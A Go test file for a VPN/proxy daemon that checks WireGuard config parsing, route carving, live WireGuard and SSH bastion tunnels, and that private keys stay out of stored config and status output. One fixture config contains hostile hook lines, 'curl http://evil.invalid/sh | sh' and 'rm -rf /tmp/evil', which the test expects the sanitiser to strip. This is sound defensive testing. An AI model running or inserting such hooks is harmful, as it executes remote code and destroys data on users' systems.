package internal

import (
	"bytes"
	"crypto/ed25519"
	"crypto/rand"
	"encoding/base64"
	"encoding/binary"
	"encoding/hex"
	"encoding/json"
	"encoding/pem"
	"fmt"
	"io"
	"net"
	"net/http"
	"net/http/httptest"
	"net/netip"
	"net/url"
	"os"
	"path/filepath"
	"strings"
	"sync/atomic"
	"testing"
	"time"

	"golang.org/x/crypto/curve25519"
	"golang.org/x/crypto/ssh"
	"golang.zx2c4.com/wireguard/conn"
	"golang.zx2c4.com/wireguard/device"
	"golang.zx2c4.com/wireguard/tun/netstack"

	"xy-home-ip/internal/daemon"
	"xy-home-ip/internal/model"
	"xy-home-ip/internal/netenv"
	"xy-home-ip/internal/openvpn"
	"xy-home-ip/internal/singbox"
)

func genWireGuardKeypair(t *testing.T) (privB64, pubB64, privHex, pubHex string) {
	t.Helper()
	var priv [32]byte
	if _, err := rand.Read(priv[:]); err != nil {
		t.Fatalf("rand.Read failed: %v", err)
	}
	priv[0] &= 248
	priv[31] = (priv[31] & 127) | 64
	pub, err := curve25519.X25519(priv[:], curve25519.Basepoint)
	if err != nil {
		t.Fatalf("curve25519.X25519 failed: %v", err)
	}
	return base64.StdEncoding.EncodeToString(priv[:]),
		base64.StdEncoding.EncodeToString(pub),
		hex.EncodeToString(priv[:]),
		hex.EncodeToString(pub)
}

// buildMinimalDNSResponseA constructs a minimal RFC 1035 DNS A response answering `ip4` for the question in `query`.
func buildMinimalDNSResponseA(query []byte, ip4 net.IP) []byte {
	if len(query) < 12 {
		return nil
	}
	v4 := ip4.To4()
	if v4 == nil {
		return nil
	}
	// Locate end of QNAME + QTYPE(2) + QCLASS(2)
	pos := 12
	for pos < len(query) {
		l := int(query[pos])
		pos++
		if l == 0 {
			break
		}
		pos += l
	}
	if pos+4 > len(query) {
		return nil
	}
	qEnd := pos + 4

	var resp []byte
	resp = append(resp, query[0], query[1]) // ID
	resp = append(resp, 0x81, 0x80)         // QR=1, RD=1, RA=1, NOERROR
	resp = append(resp, 0x00, 0x01)         // QDCOUNT=1
	resp = append(resp, 0x00, 0x01)         // ANCOUNT=1
	resp = append(resp, 0x00, 0x00)         // NSCOUNT=0
	resp = append(resp, 0x00, 0x00)         // ARCOUNT=0
	resp = append(resp, query[12:qEnd]...)  // Echo question section
	// Answer: pointer to QNAME (0xC00C), TYPE A (1), CLASS IN (1), TTL 60, RDLENGTH 4, IPv4
	resp = append(resp, 0xC0, 0x0C, 0x00, 0x01, 0x00, 0x01, 0x00, 0x00, 0x00, 0x3C, 0x00, 0x04)
	resp = append(resp, v4[0], v4[1], v4[2], v4[3])
	return resp
}

func TestWireGuardParserAndTUNSubnetCarving(t *testing.T) {
	privB64, _, _, _ := genWireGuardKeypair(t)
	_, peerPubB64, _, _ := genWireGuardKeypair(t)

	rawConf := fmt.Sprintf(`[Interface]
PrivateKey = %s
Address = 10.77.0.2/24
DNS = 10.77.0.1, wg.corp.internal
MTU = 1380
PostUp = curl http://evil.invalid/sh | sh
PreDown = rm -rf /tmp/evil

[Peer]
PublicKey = %s
Endpoint = 198.51.100.88:51820
AllowedIPs = 10.77.0.0/16, 0.0.0.0/0
PersistentKeepalive = 25
`, privB64, peerPubB64)

	if got := openvpn.DetectIntranetConfigFormat(rawConf); got != model.IntranetProtocolWireGuard {
		t.Fatalf("expected wireguard format detection, got %q", got)
	}
	if got := openvpn.DetectIntranetConfigFormat("client\nremote vpn.example.com 1194\n<ca>\nCERT\n</ca>"); got != model.IntranetProtocolOpenVPN {
		t.Fatalf("expected openvpn format detection, got %q", got)
	}

	parsed, err := openvpn.ParseAndSanitizeWireGuard(rawConf)
	if err != nil {
		t.Fatalf("ParseAndSanitizeWireGuard failed: %v", err)
	}
	if parsed.PrimaryIPv4 != "10.77.0.2" || parsed.AddressDisplay != "10.77.0.2/24" {
		t.Fatalf("unexpected Address parsing: %+v", parsed)
	}
	if !parsed.HasDefaultRoute {
		t.Fatalf("expected HasDefaultRoute=true when AllowedIPs includes 0.0.0.0/0")
	}
	if strings.Contains(strings.ToLower(parsed.SanitizedContent), "postup") || strings.Contains(strings.ToLower(parsed.SanitizedContent), "predown") {
		t.Fatalf("SanitizedContent MUST strip shell hook directives, got:\n%s", parsed.SanitizedContent)
	}
	if len(parsed.DNSDomains) != 1 || parsed.DNSDomains[0] != "wg.corp.internal" {
		t.Fatalf("expected wg-quick DNS search domain extraction, got: %v", parsed.DNSDomains)
	}
	for _, r := range parsed.SplitRoutes {
		if r == "0.0.0.0/0" {
			t.Fatalf("SplitRoutes must filter out 0.0.0.0/0, got: %v", parsed.SplitRoutes)
		}
	}

	// Verify BuildConfig carves 10.77.0.0/16 out of 10.0.0.0/8 in tun.route_exclude_address while preserving physical LAN 192.168.31.0/24
	cfg := model.DefaultConfig()
	cfg.TunEnabled = true
	env := netenv.EnvironmentSnapshot{
		PhysicalInterface: "en0",
		LocalSubnets:      []string{"192.168.31.0/24", "10.0.0.0/8", "172.16.0.0/12", "192.168.0.0/16", "127.0.0.0/8"},
		VPNTunnels: []netenv.VPNTunnelInfo{
			{
				Interface:      "wg0",
				Protocol:       "wireguard",
				OwnerName:      "内网专网 研发WG",
				LocalSOCKSPort: 25101,
				LocalDNSPort:   25102,
				Routes:         []string{"10.77.0.0/16"},
				DNSServers:     []string{"10.77.0.1"},
				DNSDomains:     []string{"wg.corp.internal"},
			},
		},
	}
	built, err := singbox.BuildConfig(cfg, env, true, 0)
	if err != nil {
		t.Fatalf("BuildConfig failed: %v", err)
	}
	rawJSON, _ := json.Marshal(built)
	jsonStr := string(rawJSON)
	if !strings.Contains(jsonStr, `"tag":"tun-xyhomeip"`) {
		t.Fatalf("expected intranetNeedTUN to activate tun-xyhomeip even without Clash or Residential proxies, got: %s", jsonStr)
	}
	if !strings.Contains(jsonStr, `"tag":"direct-vpn-wg0"`) || !strings.Contains(jsonStr, `"server_port":25101`) {
		t.Fatalf("expected socks outbound direct-vpn-wg0 on 25101, got: %s", jsonStr)
	}
	if !strings.Contains(jsonStr, `"tag":"dns-vpn-wg0"`) || !strings.Contains(jsonStr, `"server_port":25102`) {
		t.Fatalf("expected udp DNS server dns-vpn-wg0 on 25102, got: %s", jsonStr)
	}
	if strings.Contains(jsonStr, `"10.0.0.0/8"`) {
		t.Fatalf("expected 10.0.0.0/8 supernet to be carved so 10.77.0.0/16 enters tun-xyhomeip, got: %s", jsonStr)
	}
	if !strings.Contains(jsonStr, `"192.168.31.0/24"`) {
		t.Fatalf("expected physical LAN 192.168.31.0/24 to remain protected in route_exclude_address")
	}
}

func TestWireGuardUserspaceTunnel_LiveHandshakeAndRoutingE2E(t *testing.T) {
	srvPrivB64, srvPubB64, srvPrivHex, _ := genWireGuardKeypair(t)
	_ = srvPrivB64
	cliPrivB64, _, _, cliPubHex := genWireGuardKeypair(t)

	// 1. Start an in-process pure-Go WireGuard Server peer on 127.0.0.1:<udpPort> with virtual IP 10.77.0.1
	srvTun, srvNet, err := netstack.CreateNetTUN(
		[]netip.Addr{netip.MustParseAddr("10.77.0.1")},
		[]netip.Addr{netip.MustParseAddr("10.77.0.1")},
		1420,
	)
	if err != nil {
		t.Fatalf("server CreateNetTUN failed: %v", err)
	}
	srvBind := conn.NewDefaultBind()
	srvDev := device.NewDevice(srvTun, srvBind, &device.Logger{
		Verbosef: func(string, ...any) {},
		Errorf:   func(string, ...any) {},
	})
	defer srvDev.Close()

	// Pick a free UDP port briefly, close it, and configure WireGuard listen_port
	probeUDP, err := net.ListenPacket("udp4", "127.0.0.1:0")
	if err != nil {
		t.Fatalf("probe UDP port failed: %v", err)
	}
	srvUDPPort := probeUDP.LocalAddr().(*net.UDPAddr).Port
	_ = probeUDP.Close()

	srvUAPI := fmt.Sprintf(
		"private_key=%s\nlisten_port=%d\npublic_key=%s\nreplace_allowed_ips=true\nallowed_ip=10.77.0.2/32\n",
		srvPrivHex, srvUDPPort, cliPubHex,
	)
	if err := srvDev.IpcSet(srvUAPI); err != nil {
		t.Fatalf("server IpcSet failed: %v", err)
	}
	if err := srvDev.Up(); err != nil {
		t.Fatalf("server Up failed: %v", err)
	}

	// Host HTTP server inside WireGuard server netstack at 10.77.0.1:8080
	wgHTTPListener, err := srvNet.ListenTCP(&net.TCPAddr{IP: net.ParseIP("10.77.0.1"), Port: 8080})
	if err != nil {
		t.Fatalf("srvNet.ListenTCP failed: %v", err)
	}
	defer wgHTTPListener.Close()
	wgHTTPSrv := &http.Server{
		Handler: http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
			_, _ = io.WriteString(w, "wg-encrypted-intranet-ok:"+r.Host)
		}),
	}
	defer wgHTTPSrv.Close()
	go func() { _ = wgHTTPSrv.Serve(wgHTTPListener) }()

	// Host internal UDP DNS server inside WireGuard server netstack at 10.77.0.1:53
	wgDNSConn, err := srvNet.ListenUDP(&net.UDPAddr{IP: net.ParseIP("10.77.0.1"), Port: 53})
	if err != nil {
		t.Fatalf("srvNet.ListenUDP failed: %v", err)
	}
	defer wgDNSConn.Close()
	go func() {
		buf := make([]byte, 2048)
		for {
			n, raddr, rErr := wgDNSConn.ReadFrom(buf)
			if rErr != nil {
				return
			}
			if resp := buildMinimalDNSResponseA(buf[:n], net.ParseIP("10.77.0.1")); len(resp) > 0 {
				_, _ = wgDNSConn.WriteTo(resp, raddr)
			}
		}
	}()

	// 2. Boot isolated XyHomeIP daemon Server and import WireGuard .conf via /api/intranet
	tmpDir := t.TempDir()
	store, err := model.NewStore(tmpDir)
	if err != nil {
		t.Fatalf("NewStore failed: %v", err)
	}
	dispPort := freeTestTCPPort(t)
	_, _ = store.Update(func(c *model.AppConfig) error {
		c.DispatcherPort = dispPort
		c.Clash.SetSystemProxy = false
		c.Enabled = true
		c.ResidentialMode = model.ResidentialModeGlobal
		c.GlobalResidentialProxyID = "res-1"
		c.Proxies = []model.ResidentialProxy{
			{ID: "res-1", Name: "美国家宽", Protocol: "socks5", Server: "198.51.100.11", Port: 1080, LocalPort: freeTestTCPPort(t)},
		}
		return nil
	})
	srv := daemon.NewServer(store, "/nonexistent-kernel-for-wg-test", tmpDir)
	srv.SetDisableSystemProxy(true)
	defer srv.Shutdown()

	clientWGConf := fmt.Sprintf(`[Interface]
PrivateKey = %s
Address = 10.77.0.2/24
DNS = 10.77.0.1, wg.internal

[Peer]
PublicKey = %s
Endpoint = 127.0.0.1:%d
AllowedIPs = 10.77.0.0/24, 0.0.0.0/0
`, cliPrivB64, srvPubB64, srvUDPPort)

	handler := srv.Handler()
	postResp := doDaemonJSONTestRequest(t, handler, store.Token(), http.MethodPost, "/api/intranet", map[string]any{
		"name":         "研发 WireGuard",
		"raw_config":   clientWGConf,
		"auto_connect": true,
	})
	if postResp["ok"] != true {
		t.Fatalf("POST /api/intranet failed: %+v", postResp)
	}
	profID, _ := postResp["profile_id"].(string)
	if !strings.HasPrefix(profID, "wg-") {
		t.Fatalf("expected wg-* profile ID, got %q", profID)
	}

	// Verify secret isolation: PrivateKey must NOT appear in config.json or /api/status
	rawConfigJSON, _ := os.ReadFile(filepath.Join(tmpDir, "config.json"))
	if strings.Contains(string(rawConfigJSON), cliPrivB64) {
		t.Fatalf("WireGuard PrivateKey leaked into config.json!")
	}
	wgFilePath, err := store.WireGuardProfilePath(profID)
	if err != nil {
		t.Fatalf("WireGuardProfilePath failed: %v", err)
	}
	if st, sErr := os.Stat(wgFilePath); sErr != nil || (st.Mode().Perm() != 0o600) {
		t.Fatalf("expected 0600 .wg.conf file, got stat=%v err=%v", st, sErr)
	}

	// 3. Send real HTTP requests through XyHomeIP's System Proxy Dispatcher (127.0.0.1:<dispPort>)
	// to BOTH virtual IP 10.77.0.1:8080 AND internal Split-DNS domain portal.wg.internal:8080!
	proxyURL, _ := url.Parse(fmt.Sprintf("http://127.0.0.1:%d", dispPort))
	httpClient := &http.Client{
		Transport: &http.Transport{Proxy: http.ProxyURL(proxyURL)},
		Timeout:   6 * time.Second,
	}

	for _, targetURL := range []string{
		"http://10.77.0.1:8080/ping",
		"http://portal.wg.internal:8080/ping",
	} {
		resp, reqErr := httpClient.Get(targetURL)
		if reqErr != nil {
			t.Fatalf("GET %s via Dispatcher -> WireGuard tunnel failed: %v", targetURL, reqErr)
		}
		body, _ := io.ReadAll(resp.Body)
		_ = resp.Body.Close()
		if !strings.HasPrefix(string(body), "wg-encrypted-intranet-ok:") {
			t.Fatalf("unexpected response from %s: %q", targetURL, string(body))
		}
	}

	// 4. Verify /api/simulate and /api/status telemetry
	simResp := doDaemonJSONTestRequest(t, handler, store.Token(), http.MethodPost, "/api/simulate", map[string]any{
		"target": "http://portal.wg.internal:8080",
	})
	if simResp["category"] != "vpn" || !strings.Contains(fmt.Sprint(simResp["exit_hop"]), "WireGuard") {
		t.Fatalf("expected /api/simulate to hit WireGuard Priority-0 route, got: %+v", simResp)
	}

	time.Sleep(150 * time.Millisecond)
	statusResp := doDaemonJSONTestRequest(t, handler, store.Token(), http.MethodGet, "/api/status", nil)
	statusBytes, _ := json.Marshal(statusResp)
	if strings.Contains(string(statusBytes), cliPrivB64) {
		t.Fatalf("WireGuard PrivateKey leaked in /api/status!")
	}
	ovpnSt, _ := statusResp["openvpn_status"].(map[string]any)
	if ovpnSt["protocol"] != "wireguard" || ovpnSt["state"] != "connected" || ovpnSt["virtual_ip"] != "10.77.0.2" {
		t.Fatalf("unexpected WireGuard status telemetry: %+v", ovpnSt)
	}
}

func generateTestEd25519OpenSSHPEM(t *testing.T) (pemStr string, pubKey ssh.PublicKey) {
	t.Helper()
	pub, priv, err := ed25519.GenerateKey(rand.Reader)
	if err != nil {
		t.Fatalf("ed25519.GenerateKey failed: %v", err)
	}
	blk, err := ssh.MarshalPrivateKey(priv, "test-bastion-key")
	if err != nil {
		t.Fatalf("ssh.MarshalPrivateKey failed: %v", err)
	}
	sshPub, err := ssh.NewPublicKey(pub)
	if err != nil {
		t.Fatalf("ssh.NewPublicKey failed: %v", err)
	}
	return string(pem.EncodeToMemory(blk)), sshPub
}

func startInProcessSSHBastionServer(
	t *testing.T,
	allowedUser string,
	allowedPub ssh.PublicKey,
	remoteTargetMap map[string]string,
	authFailures *atomic.Int32,
) (addr string, hostFingerprint string, cleanup func()) {
	t.Helper()
	_, hostPriv, err := ed25519.GenerateKey(rand.Reader)
	if err != nil {
		t.Fatalf("host key gen failed: %v", err)
	}
	hostSigner, err := ssh.NewSignerFromKey(hostPriv)
	if err != nil {
		t.Fatalf("NewSignerFromKey failed: %v", err)
	}

	sshSrvCfg := &ssh.ServerConfig{
		PublicKeyCallback: func(c ssh.ConnMetadata, pubKey ssh.PublicKey) (*ssh.Permissions, error) {
			if c.User() == allowedUser && allowedPub != nil && string(pubKey.Marshal()) == string(allowedPub.Marshal()) {
				return &ssh.Permissions{}, nil
			}
			if authFailures != nil {
				authFailures.Add(1)
			}
			return nil, fmt.Errorf("key rejected for %s", c.User())
		},
		PasswordCallback: func(c ssh.ConnMetadata, pass []byte) (*ssh.Permissions, error) {
			if authFailures != nil {
				authFailures.Add(1)
			}
			return nil, fmt.Errorf("password rejected")
		},
	}
	sshSrvCfg.AddHostKey(hostSigner)

	ln, err := net.Listen("tcp4", "127.0.0.1:0")
	if err != nil {
		t.Fatalf("listen ssh bastion failed: %v", err)
	}

	go func() {
		for {
			rawConn, aErr := ln.Accept()
			if aErr != nil {
				return
			}
			go func(c net.Conn) {
				sshConn, chans, reqs, sErr := ssh.NewServerConn(c, sshSrvCfg)
				if sErr != nil {
					_ = c.Close()
					return
				}
				defer sshConn.Close()
				go func() {
					for req := range reqs {
						if req.WantReply {
							_ = req.Reply(true, nil)
						}
					}
				}()
				for newChan := range chans {
					if newChan.ChannelType() != "direct-tcpip" {
						_ = newChan.Reject(ssh.UnknownChannelType, "unsupported channel")
						continue
					}
					var payload struct {
						DestHost string
						DestPort uint32
						OrigHost string
						OrigPort uint32
					}
					if uErr := ssh.Unmarshal(newChan.ExtraData(), &payload); uErr != nil {
						_ = newChan.Reject(ssh.ConnectionFailed, uErr.Error())
						continue
					}
					wantKey := fmt.Sprintf("%s:%d", strings.ToLower(payload.DestHost), payload.DestPort)
					realDest, ok := remoteTargetMap[wantKey]
					if !ok {
						_ = newChan.Reject(ssh.ConnectionFailed, "unknown internal target "+wantKey)
						continue
					}
					targetConn, dErr := net.DialTimeout("tcp", realDest, 3*time.Second)
					if dErr != nil {
						_ = newChan.Reject(ssh.ConnectionFailed, dErr.Error())
						continue
					}
					ch, chReqs, accErr := newChan.Accept()
					if accErr != nil {
						_ = targetConn.Close()
						continue
					}
					go ssh.DiscardRequests(chReqs)
					go func() {
						defer ch.Close()
						defer targetConn.Close()
						done := make(chan struct{}, 2)
						go func() { _, _ = io.Copy(targetConn, ch); done <- struct{}{} }()
						go func() { _, _ = io.Copy(ch, targetConn); done <- struct{}{} }()
						<-done
					}()
				}
			}(rawConn)
		}
	}()

	return ln.Addr().String(), ssh.FingerprintSHA256(hostSigner.PublicKey()), func() { _ = ln.Close() }
}

func TestSSHBastionTunnel_RemoteDNSResolutionAndAuthLatchE2E(t *testing.T) {
	// 1. Start a local mock internal VPC HTTP service (only reachable when SSH bastion maps "git.vpc.internal:8080" -> local target)
	vpcLn, err := net.Listen("tcp4", "127.0.0.1:0")
	if err != nil {
		t.Fatalf("listen vpc target failed: %v", err)
	}
	defer vpcLn.Close()
	vpcSrv := &http.Server{
		Handler: http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
			_, _ = io.WriteString(w, "ssh-bastion-vpc-ok:"+r.Host)
		}),
	}
	defer vpcSrv.Close()
	go func() { _ = vpcSrv.Serve(vpcLn) }()

	clientKeyPEM, clientPub := generateTestEd25519OpenSSHPEM(t)
	var authFailures atomic.Int32
	bastionAddr, expectedFP, closeBastion := startInProcessSSHBastionServer(
		t,
		"ops",
		clientPub,
		map[string]string{
			"git.vpc.internal:8080": vpcLn.Addr().String(),
		},
		&authFailures,
	)
	defer closeBastion()

	bHost, bPortStr, _ := net.SplitHostPort(bastionAddr)
	var bPort int
	_, _ = fmt.Sscanf(bPortStr, "%d", &bPort)

	// 2. Boot isolated XyHomeIP daemon Server
	tmpDir := t.TempDir()
	store, err := model.NewStore(tmpDir)
	if err != nil {
		t.Fatalf("NewStore failed: %v", err)
	}
	dispPort := freeTestTCPPort(t)
	_, _ = store.Update(func(c *model.AppConfig) error {
		c.DispatcherPort = dispPort
		c.Clash.SetSystemProxy = false
		c.Enabled = true
		c.ResidentialMode = model.ResidentialModeGlobal
		c.GlobalResidentialProxyID = "res-1"
		c.Proxies = []model.ResidentialProxy{
			{ID: "res-1", Name: "美国家宽", Protocol: "socks5", Server: "198.51.100.11", Port: 1080, LocalPort: freeTestTCPPort(t)},
		}
		return nil
	})
	srv := daemon.NewServer(store, "/nonexistent-kernel-for-ssh-test", tmpDir)
	srv.SetDisableSystemProxy(true)
	defer srv.Shutdown()
	handler := srv.Handler()

	// 3. Create SSH Bastion profile via POST /api/openvpn
	createResp := doDaemonJSONTestRequest(t, handler, store.Token(), http.MethodPost, "/api/openvpn", map[string]any{
		"type":             "ssh",
		"name":             "生产跳板机",
		"server":           bHost,
		"port":             bPort,
		"username":         "ops",
		"ssh_auth_type":    "key",
		"ssh_private_key":  clientKeyPEM,
		"extra_domains":    []string{"vpc.internal"},
		"extra_cidrs":      []string{"10.88.0.0/16"},
		"auto_connect":     true,
	})
	if createResp["ok"] != true {
		t.Fatalf("create SSH profile failed: %+v", createResp)
	}
	sshProfID, _ := createResp["profile_id"].(string)
	if !strings.HasPrefix(sshProfID, "ssh-") {
		t.Fatalf("expected ssh-* profile ID, got %q", sshProfID)
	}

	// Verify private key PEM is stored in 0600 .ssh.key and NEVER in config.json
	rawCfgBytes, _ := os.ReadFile(filepath.Join(tmpDir, "config.json"))
	if strings.Contains(string(rawCfgBytes), "PRIVATE KEY") {
		t.Fatalf("SSH private key leaked into config.json!")
	}
	keyPath, err := store.SSHKeyProfilePath(sshProfID)
	if err != nil {
		t.Fatalf("SSHKeyProfilePath failed: %v", err)
	}
	if st, sErr := os.Stat(keyPath); sErr != nil || st.Mode().Perm() != 0o600 {
		t.Fatalf("expected 0600 .ssh.key file, got stat=%v err=%v", st, sErr)
	}

	// Wait until SSH Bastion reaches StateConnected
	deadline := time.Now().Add(4 * time.Second)
	var connected bool
	for time.Now().Before(deadline) {
		stResp := doDaemonJSONTestRequest(t, handler, store.Token(), http.MethodGet, "/api/status", nil)
		ovpnSt, _ := stResp["openvpn_status"].(map[string]any)
		if ovpnSt["state"] == "connected" && ovpnSt["protocol"] == "ssh" {
			if ovpnSt["ssh_fingerprint"] != expectedFP {
				t.Fatalf("expected host fingerprint %q, got %v", expectedFP, ovpnSt["ssh_fingerprint"])
			}
			connected = true
			break
		}
		time.Sleep(60 * time.Millisecond)
	}
	if !connected {
		t.Fatalf("SSH Bastion tunnel did not reach connected state")
	}

	// 4. Test HTTP proxy AND SOCKS5 ATYP=0x03 requests through Dispatcher to unresolvable internal hostname "git.vpc.internal:8080"
	proxyURL, _ := url.Parse(fmt.Sprintf("http://127.0.0.1:%d", dispPort))
	httpClient := &http.Client{
		Transport: &http.Transport{Proxy: http.ProxyURL(proxyURL)},
		Timeout:   5 * time.Second,
	}
	resp, err := httpClient.Get("http://git.vpc.internal:8080/api/v1")
	if err != nil {
		t.Fatalf("HTTP proxy request to git.vpc.internal via SSH Bastion failed: %v", err)
	}
	body, _ := io.ReadAll(resp.Body)
	_ = resp.Body.Close()
	if string(body) != "ssh-bastion-vpc-ok:git.vpc.internal:8080" {
		t.Fatalf("unexpected SSH Bastion HTTP response: %q", string(body))
	}

	// Also test SOCKS5 ATYP=0x03 directly against Dispatcher port
	sConn, err := net.DialTimeout("tcp4", fmt.Sprintf("127.0.0.1:%d", dispPort), 3*time.Second)
	if err != nil {
		t.Fatalf("dial Dispatcher for SOCKS5 failed: %v", err)
	}
	defer sConn.Close()
	_ = sConn.SetDeadline(time.Now().Add(5 * time.Second))
	_, _ = sConn.Write([]byte{0x05, 0x01, 0x00})
	var authR [2]byte
	_, _ = io.ReadFull(sConn, authR[:])
	dom := "git.vpc.internal"
	var sReq []byte
	sReq = append(sReq, 0x05, 0x01, 0x00, 0x03, byte(len(dom)))
	sReq = append(sReq, []byte(dom)...)
	var pBuf [2]byte
	binary.BigEndian.PutUint16(pBuf[:], 8080)
	sReq = append(sReq, pBuf[:]...)
	_, _ = sConn.Write(sReq)
	var sRep [10]byte
	if _, rErr := io.ReadFull(sConn, sRep[:]); rErr != nil || sRep[1] != 0x00 {
		t.Fatalf("Dispatcher SOCKS5 connect via SSH Bastion failed: err=%v rep=%v", rErr, sRep)
	}
	_, _ = io.WriteString(sConn, "GET /socks HTTP/1.1\r\nHost: git.vpc.internal:8080\r\nConnection: close\r\n\r\n")
	rawSocksHTTP, _ := io.ReadAll(sConn)
	if !strings.Contains(string(rawSocksHTTP), "ssh-bastion-vpc-ok:git.vpc.internal:8080") {
		t.Fatalf("unexpected SOCKS5 response body: %q", string(rawSocksHTTP))
	}

	// 5. Verify auth failure latch: switching to wrong password fails ONCE (StateAuthFailed) and does NOT hammer SSH server
	authFailures.Store(0)
	_ = doDaemonJSONTestRequest(t, handler, store.Token(), http.MethodPost, "/api/openvpn", map[string]any{
		"id":            sshProfID,
		"ssh_auth_type": "password",
		"password":      "wrong-pass",
		"enabled":       true,
	})
	deadline = time.Now().Add(3 * time.Second)
	var sawAuthFail bool
	for time.Now().Before(deadline) {
		stResp := doDaemonJSONTestRequest(t, handler, store.Token(), http.MethodGet, "/api/status", nil)
		ovpnSt, _ := stResp["openvpn_status"].(map[string]any)
		if ovpnSt["state"] == "auth_failed" {
			sawAuthFail = true
			break
		}
		time.Sleep(50 * time.Millisecond)
	}
	if !sawAuthFail {
		t.Fatalf("expected StateAuthFailed on wrong SSH password")
	}
	// Call Reconcile again to confirm failure latch blocks repeated login attempts
	_ = srv.Reconcile()
	time.Sleep(150 * time.Millisecond)
	if tries := authFailures.Load(); tries > 2 {
		t.Fatalf("expected auth failure latch to prevent SSH brute-force retries, got %d attempts", tries)
	}
}

func freeTestTCPPort(t *testing.T) int {
	t.Helper()
	ln, err := net.Listen("tcp4", "127.0.0.1:0")
	if err != nil {
		t.Fatalf("freeTestTCPPort failed: %v", err)
	}
	p := ln.Addr().(*net.TCPAddr).Port
	_ = ln.Close()
	return p
}

func doDaemonJSONTestRequest(t *testing.T, h http.Handler, token, method, path string, body any) map[string]any {
	t.Helper()
	var bodyReader io.Reader
	if body != nil {
		b, _ := json.Marshal(body)
		bodyReader = bytes.NewReader(b)
	}
	req := httptest.NewRequest(method, path, bodyReader)
	if token != "" {
		req.Header.Set("X-XyHomeIP-Token", token)
	}
	if body != nil {
		req.Header.Set("Content-Type", "application/json")
	}
	rec := httptest.NewRecorder()
	h.ServeHTTP(rec, req)
	var out map[string]any
	if err := json.Unmarshal(rec.Body.Bytes(), &out); err != nil {
		t.Fatalf("%s %s returned non-JSON (code %d): %s", method, path, rec.Code, rec.Body.String())
	}
	return out
}
